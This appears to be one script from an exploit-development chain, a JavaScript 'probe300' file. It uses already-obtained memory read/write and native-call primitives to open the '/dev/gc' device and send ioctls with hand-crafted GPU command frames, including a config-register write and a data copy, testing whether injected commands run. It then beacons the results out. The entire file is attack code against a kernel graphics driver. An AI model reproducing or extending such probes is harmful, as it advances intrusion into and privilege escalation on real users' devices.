// probe300 — SET then READBACK inside one round, with a READ immediately after
// the SET frame (probe293 style: an injection is only flushed when the
// 0x40108129 read follows it in the same round).
// R0: open
// R1: [frame SET 0x28ed=0x64de0005, READ (flush), close,
//      frame COPY_DATA 0x28ed -> 0x226e, READ (readback)]
// Readback meanings: 0x64de0005 = SET committed; 0x5 = frames alive but SET
// ignored; 0xff00000 = the copy frame still did not execute.
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let setr = -2, flushr = -2, closer = -2, copyr = -2, readr = -2, pt = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function setset(reg, value) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0xc0016800); // SET_CONFIG_REG
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000); // NOP count3 absorbs forced idx10
}
function setframe(src) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); // COPY_DATA, 6 dw
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  setset(0x28ed, 0x64de0005);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'set' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  flushr = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  closer = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  copyr = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  readr = v[5] === null ? -2 : Number(BigInt.asIntN(64, v[5]));
  pt = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P300', `fd=${fd}|set=${setr}|flush=${flushr}|close=${closer}|copy=${copyr}|read=${readr}|pt=${h(pt)}|e${e}`);
}
